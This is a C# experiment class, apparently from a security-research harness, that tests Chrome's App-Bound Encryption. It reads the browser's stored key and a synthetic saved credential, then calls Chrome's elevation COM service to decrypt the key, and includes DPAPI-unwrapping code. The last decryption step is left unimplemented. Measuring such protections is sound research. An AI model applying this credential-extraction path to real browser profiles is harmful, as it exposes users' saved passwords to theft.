using CapabilityEvaluator.Environment;
using CapabilityEvaluator.Models;
using System.Runtime.InteropServices;
using System.Text;

namespace CapabilityEvaluator.Experiments;

public sealed class AbeA1DirectDecryptExperiment : IExperiment
{
    public string ExperimentId => "ABE-E1-A1-DIRECT";

    private const string TargetRealm = "http://localhost:5080/";
    private const string TargetUsername = "abe-test";
    private const string KnownPassword = "ABETEST12345";

    private IntPtr elevatorPtr = IntPtr.Zero;

    private enum Stage
    {
        NotStarted,
        LocatedProfile,
        ReadLocalState,
        ReadLoginData,
        CreatedElevator,
        DecryptData,
        UnwrappedV20,
        ComparedPlaintext
    }

    public Task<ExperimentResult> RunAsync(
        string runId,
        CancellationToken cancellationToken)
    {
        cancellationToken.ThrowIfCancellationRequested();

        if (!OperatingSystem.IsWindows())
        {
            throw new PlatformNotSupportedException(
                "This experiment requires Windows.");
        }

        var stage = Stage.NotStarted;

        try
        {
            var userDataDir =
                ChromeEnvironmentChecker.GetExpectedUserDataDirectory();

            var localStatePath = Path.Combine(userDataDir, "Local State");
            var loginDataPath = Path.Combine(
                userDataDir, "Default", "Login Data");

            if (!File.Exists(localStatePath) ||
                !File.Exists(loginDataPath))
            {
                return Task.FromResult(Inconclusive(
                    runId, stage,
                    "Local State or Login Data not found at the expected profile path.",
                    "The experiment never reached the ABE boundary."));
            }
            stage = Stage.LocatedProfile;

            var wrappedKey = LocalStateReader.ReadAppBoundKey(localStatePath);
            if (wrappedKey is null || wrappedKey.Length == 0)
            {
                return Task.FromResult(Inconclusive(
                    runId, stage,
                    "os_crypt.app_bound_encrypted_key missing, unreadable, " +
                    "or not APPB-prefixed.",
                    "No ABE-protected key material present to test."));
            }
            stage = Stage.ReadLocalState;

            var encryptedValue = LoginDataReader.ReadV20Credential(
                loginDataPath, TargetRealm, TargetUsername);

            if (encryptedValue is null)
            {
                return Task.FromResult(Inconclusive(
                    runId, stage,
                    "Synthetic abe-test v20 credential not found.",
                    "The known-plaintext target is missing; cannot evaluate."));
            }
            stage = Stage.ReadLoginData;

            var elevatorReached = TryCreateElevator(out var createHresult);
            if (!elevatorReached)
            {
                return Task.FromResult(Inconclusive(
                    runId, stage,
                    $"IElevator could not be instantiated " +
                    $"(HRESULT 0x{createHresult:X8}).",
                    "Infrastructure failure before the ABE boundary was tested."));
            }
            stage = Stage.CreatedElevator;

            var attempt = AttemptKeyUnwrap(wrappedKey, encryptedValue);

            if (!attempt.KeyReturned)
            {
                stage = Stage.DecryptData;

                var attributed = IsCallerValidationRejection(
                    attempt.HResult, attempt.Stage);

                return Task.FromResult(
                    attributed
                        ? Denied(
                            runId, stage,
                            $"DecryptData rejected at sub-stage " +
                            $"'{attempt.Stage}' with HRESULT " +
                            $"0x{attempt.HResult:X8}.",
                            "A1 decryption attempt refused before plaintext " +
                            "recovery; rejection attributed to caller validation.")
                        : Inconclusive(
                            runId, stage,
                            $"DecryptData failed with HRESULT " +
                            $"0x{attempt.HResult:X8} at sub-stage " +
                            $"'{attempt.Stage}', but the failure is not " +
                            "attributable to caller validation.",
                            "Infrastructure or interface failure; the ABE " +
                            "enforcement boundary was not conclusively tested."));
            }

            stage = Stage.UnwrappedV20;

            if (attempt.Plaintext is null)
            {
                return Task.FromResult(AllowedButInconclusive(
                    runId, stage,
                    "Key unwrap returned a key but the v20 plaintext was " +
                    "not recovered.",
                    "ABE boundary crossed but plaintext recovery not verified."));
            }

            stage = Stage.ComparedPlaintext;

            var matches = PlaintextComparer.Matches(
                attempt.Plaintext, KnownPassword);

            return Task.FromResult(
                matches
                    ? new ExperimentResult(
                        ExperimentId: ExperimentId,
                        RunId: runId,
                        Timestamp: DateTimeOffset.Now,
                        Capability:
                            "A1 (same-user, non-admin, no injection, no debugging)",
                        TargetProperty: "ABE-PROP-01",
                        OperationOutcome: OperationOutcome.Allowed,
                        PropertyOutcome: PropertyOutcome.ViolationDemonstrated,
                        EvidenceQuality: EvidenceQuality.Sufficient,
                        Observation:
                            "Exact synthetic plaintext recovered by an " +
                            "independent A1 process through the tested ABE path.",
                        Limitations:
                            "Single-machine, single-credential result. Does " +
                            "not generalise to all Chrome profiles or " +
                            "configurations.")
                    : AllowedButInconclusive(
                        runId, stage,
                        "Plaintext recovered but did not match the known " +
                        "synthetic value.",
                        "Unexpected result; re-verify the target credential " +
                        "and the known plaintext constant."));
        }
        catch (Exception ex)
        {
            return Task.FromResult(Inconclusive(
                runId, stage,
                $"Exception at stage '{stage}': {ex.GetType().Name}: {ex.Message}",
                "Experiment aborted; no conclusion can be drawn."));
        }
        finally
        {
            if (elevatorPtr != IntPtr.Zero)
            {
                Marshal.Release(elevatorPtr);
                elevatorPtr = IntPtr.Zero;
            }
        }
    }
    private DecryptAttempt AttemptKeyUnwrap(
        byte[] wrappedKey, byte[] encryptedValue)
    {
        var decrypt = CallDecryptData(wrappedKey);

        if (decrypt.Key is null)
        {
            return new DecryptAttempt(
                KeyReturned: false,
                Plaintext: null,
                Stage: decrypt.Stage,
                HResult: decrypt.HResult);
        }

        var plaintext = UnwrapV20(encryptedValue, decrypt.Key);

        return new DecryptAttempt(
            KeyReturned: true,
            Plaintext: plaintext,
            Stage: "Ok",
            HResult: 0);
    }

    private (byte[]? Key, string Stage, int HResult)
        CallDecryptData(byte[] innerBlob)
    {
        int blanketResult = ComInterop.CoSetProxyBlanket(
            elevatorPtr,
            ComInterop.RPC_C_AUTHN_DEFAULT,
            ComInterop.RPC_C_AUTHZ_DEFAULT,
            new IntPtr(-1),
            ComInterop.RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
            ComInterop.RPC_C_IMP_LEVEL_IMPERSONATE,
            IntPtr.Zero,
            ComInterop.EOAC_DYNAMIC_CLOAKING);

        if (blanketResult != 0)
        {
            return (null,
                    $"CallDecryptData(CoSetProxyBlanket=0x{blanketResult:X8})",
                    blanketResult);
        }

        IElevatorChrome chrome =
            (IElevatorChrome)Marshal.GetObjectForIUnknown(elevatorPtr);

        IntPtr bstrIn = IntPtr.Zero;
        IntPtr bstrOut = IntPtr.Zero;
        uint lastError = 0;

        try
        {
            bstrIn = ComInterop.SysAllocStringByteLen(
                innerBlob, (uint)innerBlob.Length);
            if (bstrIn == IntPtr.Zero)
            {
                return (null, "CallDecryptData(BstrAllocFailed)",
                        unchecked((int)0x8007000E));
            }

            chrome.DecryptData(bstrIn, out bstrOut, out lastError);

            if (bstrOut == IntPtr.Zero)
            {
                return (null,
                        $"CallDecryptData(lastError={lastError})",
                        unchecked((int)0x80004005));
            }

            uint byteLen = ComInterop.SysStringByteLen(bstrOut);
            byte[] key = new byte[byteLen];
            Marshal.Copy(bstrOut, key, 0, (int)byteLen);

            return (key, "CallDecryptData", 0);
        }
        catch (COMException ex)
        {
            return (null,
                    $"CallDecryptData(lastError={lastError})",
                    ex.HResult);
        }
        finally
        {
            if (bstrIn != IntPtr.Zero) ComInterop.SysFreeString(bstrIn);
            if (bstrOut != IntPtr.Zero) ComInterop.SysFreeString(bstrOut);
        }
    }

    private byte[]? UnwrapV20(byte[] v20Blob, byte[] masterKey)
    {
        throw new NotImplementedException(
            "UnwrapV20 — researcher implementation.");
    }

    private (byte[]? Result, string Stage, int HResult)
        PeelDpapiLayers(byte[] input)
    {
        var current = input;

        for (int layer = 0; layer < 5; layer++)
        {
            var (next, ok, win32Error) = TryUnprotectDpapi(current);

            if (!ok)
            {
                if (layer == 0)
                {
                    return (null, "UnwrapDpapiLayer0", win32Error);
                }

                return (current, "Ok", 0);
            }

            current = next!;
        }

        return (null, "TooManyDpapiLayers", 0);
    }

    private (byte[]? Result, bool Ok, int Win32Error)
        TryUnprotectDpapi(byte[] input)
    {
        var inBlob = new ComInterop.DATA_BLOB
        {
            cbData = input.Length,
            pbData = Marshal.AllocHGlobal(input.Length)
        };
        Marshal.Copy(input, 0, inBlob.pbData, input.Length);

        ComInterop.DATA_BLOB outBlob;
        bool ok;
        int err;
        try
        {
            ok = ComInterop.CryptUnprotectData(
                ref inBlob,
                IntPtr.Zero,
                IntPtr.Zero,
                IntPtr.Zero,
                IntPtr.Zero,
                0,
                out outBlob);
            err = ok ? 0 : Marshal.GetLastWin32Error();
        }
        finally
        {
            Marshal.FreeHGlobal(inBlob.pbData);
        }

        if (!ok)
        {
            return (null, false, err);
        }

        var result = new byte[outBlob.cbData];
        Marshal.Copy(outBlob.pbData, result, 0, outBlob.cbData);
        ComInterop.LocalFree(outBlob.pbData);

        return (result, true, 0);
    }

    internal static class ComInterop
    {
        public const int COINIT_APARTMENTTHREADED = 0x2;
        public const int RPC_E_CHANGED_MODE = unchecked((int)0x80010106);
        public const uint CLSCTX_LOCAL_SERVER = 0x4;

        public const uint RPC_C_AUTHN_DEFAULT = 0xFFFFFFFF;
        public const uint RPC_C_AUTHZ_DEFAULT = 0xFFFFFFFF;
        public const uint RPC_C_AUTHN_LEVEL_PKT_PRIVACY = 6;
        public const uint RPC_C_IMP_LEVEL_IMPERSONATE = 3;

        public const uint EOAC_DYNAMIC_CLOAKING = 0x00000040;

        [DllImport("ole32.dll", PreserveSig = true)]
        public static extern int CoInitializeEx(
            IntPtr pvReserved,
            uint dwCoInit);

        [DllImport("ole32.dll", PreserveSig = true)]
        public static extern int CoCreateInstance(
            ref Guid rclsid,
            IntPtr pUnkOuter,
            uint dwClsContext,
            ref Guid riid,
            out IntPtr ppv);

        [DllImport("ole32.dll", PreserveSig = true)]
        public static extern int CoSetProxyBlanket(
            IntPtr pProxy,
            uint dwAuthnSvc,
            uint dwAuthzSvc,
            IntPtr pServerPrincName,
            uint dwAuthnLevel,
            uint dwImpLevel,
            IntPtr pAuthInfo,
            uint dwCapabilities);

        [DllImport("ole32.dll")]
        public static extern int CoUninitialize();

        [StructLayout(LayoutKind.Sequential)]
        public struct DATA_BLOB
        {
            public int cbData;
            public IntPtr pbData;
        }

        [DllImport("crypt32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        public static extern bool CryptUnprotectData(
            ref DATA_BLOB pDataIn,
            IntPtr ppszDataDescr,
            IntPtr pOptionalEntropy,
            IntPtr pvReserved,
            IntPtr pPromptStruct,
            uint dwFlags,
            out DATA_BLOB pDataOut);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern IntPtr LocalFree(IntPtr hMem);

        [DllImport("oleaut32.dll", SetLastError = true)]
        public static extern IntPtr SysAllocStringByteLen(
            byte[] psz, uint len);

        [DllImport("oleaut32.dll", SetLastError = true)]
        public static extern uint SysStringByteLen(IntPtr bstr);

        [DllImport("oleaut32.dll")]
        public static extern void SysFreeString(IntPtr bstr);
    }

    private bool TryCreateElevator(out int hresult)
    {
        hresult = 0;

        int initResult = ComInterop.CoInitializeEx(
            IntPtr.Zero,
            ComInterop.COINIT_APARTMENTTHREADED);

        if (initResult != 0 &&
            initResult != ComInterop.RPC_E_CHANGED_MODE)
        {
            hresult = initResult;
            return false;
        }

        var clsid = new Guid("708860E0-F641-4611-8895-7D867DD3675B");
        var iid = new Guid("1BF5208B-295F-4992-B5F4-3A9BB6494838");

        IntPtr createdPtr;
        int createResult = ComInterop.CoCreateInstance(
            ref clsid,
            IntPtr.Zero,
            ComInterop.CLSCTX_LOCAL_SERVER,
            ref iid,
            out createdPtr);

        if (createResult != 0)
        {
            hresult = createResult;
            return false;
        }

        this.elevatorPtr = createdPtr;
        hresult = 0;
        return true;
    }

    private static bool IsCallerValidationRejection(int hresult, string stage)
    {
        const int ValidationDidNotPass = unchecked((int)0x8004A007);

        return hresult == ValidationDidNotPass
            && stage.StartsWith("CallDecryptData", StringComparison.Ordinal);
    }

    private ExperimentResult Denied(
        string runId, Stage stage,
        string observation, string limitations) =>
        new(
            ExperimentId: ExperimentId,
            RunId: runId,
            Timestamp: DateTimeOffset.Now,
            Capability: "A1 (same-user, non-admin, no injection, no debugging)",
            TargetProperty: "ABE-PROP-01",
            OperationOutcome: OperationOutcome.Denied,
            PropertyOutcome: PropertyOutcome.NoViolationDemonstrated,
            EvidenceQuality: EvidenceQuality.Sufficient,
            Observation: $"[stage={stage}] {observation}",
            Limitations: limitations);

    private ExperimentResult AllowedButInconclusive(
        string runId, Stage stage,
        string observation, string limitations) =>
        new(
            ExperimentId: ExperimentId,
            RunId: runId,
            Timestamp: DateTimeOffset.Now,
            Capability: "A1 (same-user, non-admin, no injection, no debugging)",
            TargetProperty: "ABE-PROP-01",
            OperationOutcome: OperationOutcome.Allowed,
            PropertyOutcome: PropertyOutcome.Inconclusive,
            EvidenceQuality: EvidenceQuality.Partial,
            Observation: $"[stage={stage}] {observation}",
            Limitations: limitations);

    private ExperimentResult Inconclusive(
        string runId, Stage stage,
        string observation, string limitations) =>
        new(
            ExperimentId: ExperimentId,
            RunId: runId,
            Timestamp: DateTimeOffset.Now,
            Capability: "A1 (same-user, non-admin, no injection, no debugging)",
            TargetProperty: "ABE-PROP-01",
            OperationOutcome: OperationOutcome.Inconclusive,
            PropertyOutcome: PropertyOutcome.Inconclusive,
            EvidenceQuality: EvidenceQuality.Insufficient,
            Observation: $"[stage={stage}] {observation}",
            Limitations: limitations);

    private sealed record DecryptAttempt(
        bool KeyReturned, byte[]? Plaintext, string Stage, int HResult);

    private static class PlaintextComparer
    {
        public static bool Matches(byte[] recovered, string expectedUtf8)
        {
            var expected = System.Text.Encoding.UTF8.GetBytes(expectedUtf8);
            if (recovered.Length != expected.Length) return false;
            var diff = 0;
            for (int i = 0; i < recovered.Length; i++)
                diff |= recovered[i] ^ expected[i];
            return diff == 0;
        }
    }
}